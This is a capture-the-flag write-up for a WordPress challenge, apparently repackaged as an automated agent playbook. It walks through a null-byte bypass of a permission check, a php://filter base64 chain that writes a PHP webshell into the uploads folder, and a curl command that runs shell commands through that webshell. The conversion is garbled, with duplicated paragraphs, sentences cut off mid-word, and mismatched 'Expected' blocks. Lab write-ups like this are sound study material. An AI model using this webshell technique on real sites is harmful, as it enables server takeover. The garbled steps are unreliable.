---
id: challenge-blocked-18926f
name: Blocked
description: 7 solves / 919 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: misc
triggers: [blocked, encoding, patchstack alliance ctf s 02 e 01]
tools: [curl, strings, file, docker]
artifacts: [.zip, .txt, .yml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-cbfecad028a5
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Blocked

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-cbfecad028a5.json` (`TECH-F84ABAD9B2ED829C`)
**Source validation:** `imported`

## When to use

- Blocked
- encoding
- Patchstack Alliance CTF S 02 E 01

## Steps

### 1. Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with a plugin called test-plugin. It also set the directory /var/www/html/wp-content/uploads/'s permission to writable and readable. After a quick look of the plugin's source code, we can see that it has registered a REST API route at path /test/upload/ with callback function upload_something

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Blocked)-[2025.02.24|22:38:34(HKT)]
└> file attachment.zip
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Blocked)-[2025.02.24|22:38:35(HKT)]
└> unzip attachment.zip
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh
  inflating: server-given/Makefile
  inflating: server-given/.DS_Store
   creating: server-given/docker/
   creating: server-given/docker/wordpress/
   creating: server-given/docker/wordpress/toolbox/
  inflating: server-given/docker/wordpress/toolbox/Makefile
   creating: server-given/docker/wordpress/toolbox/plugins/
   creating: server-given/docker/wordpress/toolbox/plugins/test-plugin/
  inflating: server-given/docker/wordpress/toolbox/plugins/test-plugin/test-plugin.php
  inflating: server-given/docker/wordpress/toolbox/Dockerfile
 extracting: server-given/flag.txt
  inflating: server-given/Dockerfile
  inflating: server-given/.env
  inflating: server-given/docker-compose.yml
```

**Expected:** [...] $(WP_CLI) plugin activate test-plugin [...] @chmod -R 755 /var/www/html/wp-content/uploads/ ... add_action("init", "set"); [...] function set(){ update_option("secretword_is_true", "anything"); } ... function upload_something($request){ $body = $request->get_json_params(); $content = $body['content']; $name = $body['name']; [...] $write = <<<EOF <?php exit('ha?'); // $content EOF; file_put_contents($name . '.php', $write); return rest_ensure_response( "success" ); }

### 2. Enumeration (command 2)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with a plugin called test-plugin. It also set the directory /var/www/html/wp-content/uploads/'s permission to writable and readable. After a quick look of the plugin's source code, we can see that it has registered a REST API route at path /test/upload/ with callback function upload_something

```bash
function register_endpoints(){
    register_rest_route( 'test', '/upload/(?P\w+)', [
        'methods' => WP_Rest_Server::CREATABLE,
        'callback' => 'upload_something',
        'permission_callback' => 'check_request',
    ]);
}
```

**Expected:** [...] $(WP_CLI) plugin activate test-plugin [...] @chmod -R 755 /var/www/html/wp-content/uploads/ ... add_action("init", "set"); [...] function set(){ update_option("secretword_is_true", "anything"); } ... function upload_something($request){ $body = $request->get_json_params(); $content = $body['content']; $name = $body['name']; [...] $write = <<<EOF <?php exit('ha?'); // $content EOF; file_put_contents($name . '.php', $write); return rest_ensure_response( "success" ); }

### 3. Bypassing Validations

Now, before it invoke the callback function upload_something, it first checks the permission via function check_request: Which checks if the request parameter somevalue is starts with secretword_ and is not loosely equal to string secretword_is_true. If all the validations are passed (Return true), the callback function upload_something will be invoked. However, in this callback function, it also has some validations: As you can see, it'll first check if the option name (Our request parameter so

```bash
function check_request( $request ) {
    $some_value = trim( strtolower( $request['somevalue'] ) );
    if( empty( $some_value ) ) {
       return false;
    }
 
    if( ! preg_match( '/^secretword_/i', $some_value) ) {
       return false;
    }
 
    if( $some_value == 'secretword_is_true' ) {
       return false;
    }
    
    return true;
}
```

**Expected:** function upload_something($request){ $body = $request->get_json_params(); [...] $name = $body['name']; $some_value = trim( strtolower( $request['somevalue'] ) ); if(!get_option($some_value)){ echo "blocked"; exit(); } if(strlen($name) > 105){ echo "blocked."; exit(); } [...] } ... HTTP/1.1 200 OK [...] Content-Length: 9 Content-Type: application/json; charset=UTF-8 "success"

### 4. Bypassing Validations (command 2)

Now, before it invoke the callback function upload_something, it first checks the permission via function check_request: Which checks if the request parameter somevalue is starts with secretword_ and is not loosely equal to string secretword_is_true. If all the validations are passed (Return true), the callback function upload_something will be invoked. However, in this callback function, it also has some validations: As you can see, it'll first check if the option name (Our request parameter so Documented artifact: POST /?rest_route=/test/upload/anything HTTP/1.1 Host: {target_ip}:9199 Content-Length: 92 Content-Type: application/json;charset=UTF-8 { "name": "foo", "somevalue": "secretword_\u0000is_true", "content": "bar" }

**Expected:** function upload_something($request){ $body = $request->get_json_params(); [...] $name = $body['name']; $some_value = trim( strtolower( $request['somevalue'] ) ); if(!get_option($some_value)){ echo "blocked"; exit(); } if(strlen($name) > 105){ echo "blocked."; exit(); } [...] } ... HTTP/1.1 200 OK [...] Content-Length: 9 Content-Type: application/json; charset=UTF-8 "success"

### 5. Bypassing Validations (command 3)

Now, before it invoke the callback function upload_something, it first checks the permission via function check_request: Which checks if the request parameter somevalue is starts with secretword_ and is not loosely equal to string secretword_is_true. If all the validations are passed (Return true), the callback function upload_something will be invoked. However, in this callback function, it also has some validations: As you can see, it'll first check if the option name (Our request parameter so

```bash
mysql> SELECT 'secretword_\0is_true';
+---------------------+
| secretword_         |
+---------------------+
| secretword_ is_true |
+---------------------+
mysql> SELECT * FROM wp_options WHERE option_name = 'secretword_\0is_true';
+-----------+--------------------+--------------+----------+
| option_id | option_name        | option_value | autoload |
+-----------+--------------------+--------------+----------+
|       188 | secretword_is_true | anything     | auto     |
+-----------+--------------------+--------------+----------+
```

**Expected:** function upload_something($request){ $body = $request->get_json_params(); [...] $name = $body['name']; $some_value = trim( strtolower( $request['somevalue'] ) ); if(!get_option($some_value)){ echo "blocked"; exit(); } if(strlen($name) > 105){ echo "blocked."; exit(); } [...] } ... HTTP/1.1 200 OK [...] Content-Length: 9 Content-Type: application/json; charset=UTF-8 "success"

### 6. Arbitrary File Write

Now, the PHP script that we're writing is in the comment section. It also immediately call PHP function exit to stop its execution: Since we can control the start of the filename, we can leverage PHP filter chain to first remove the original PHP code by base64 decoding (convert.base64-decode). Then, we can inject our content into the PHP script, which is a base64 encoded payload. Since our content is base64 encoded, the filter chain will decode our payload, which will be a valid PHP syntax. Fina Documented artifact: php://filter/write=convert.base64-decode/resource=./shell

**Expected:** function upload_something($request){ [...] $write = <<<EOF <?php exit('ha?'); // $content EOF; file_put_contents($name . '.php', $write); [...] }

### 7. Exploitation

Armed with above information, we can write our PHP webshell via the following POST request: Base64 decoded payload: Note: The a character in the beginning is for padding. Otherwise the base64 decode filter chain will combine the original code and decode the wrong payload. After that, we can use our PHP webshell to get the flag: Flag: <REDACTED_FLAG> Documented artifact: POST /?rest_route=/test/upload/anything HTTP/1.1 Host: {target_ip}:9199 Content-Length: 215 Content-Type: application/json;charset=UTF-8 { "name": "php://filter/write=convert.base64-decode/resource=/var/www/html/wp-content/uploads/shell", "somevalue": "secretword_is_\u0000true", "content": "aPD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+" }

### 8. Exploitation (command 2)

Armed with above information, we can write our PHP webshell via the following POST request: Base64 decoded payload: Note: The a character in the beginning is for padding. Otherwise the base64 decode filter chain will combine the original code and decode the wrong payload. After that, we can use our PHP webshell to get the flag: Flag: <REDACTED_FLAG>

### 9. Exploitation (command 3)

Armed with above information, we can write our PHP webshell via the following POST request: Base64 decoded payload: Note: The a character in the beginning is for padding. Otherwise the base64 decode filter chain will combine the original code and decode the wrong payload. After that, we can use our PHP webshell to get the flag: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Blocked)-[2025.02.26|17:46:49(HKT)]
└> curl --get http://{target_ip}:9199/wp-content/uploads/shell.php --data-urlencode 'cmd=cat /flag*.txt'
��^�+ak��<REDACTED_FLAG>
```

## Placeholders to review

`S02E01`, `HKT`, `CREATABLE`, `SELECT`, `FROM`, `WHERE`, `REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
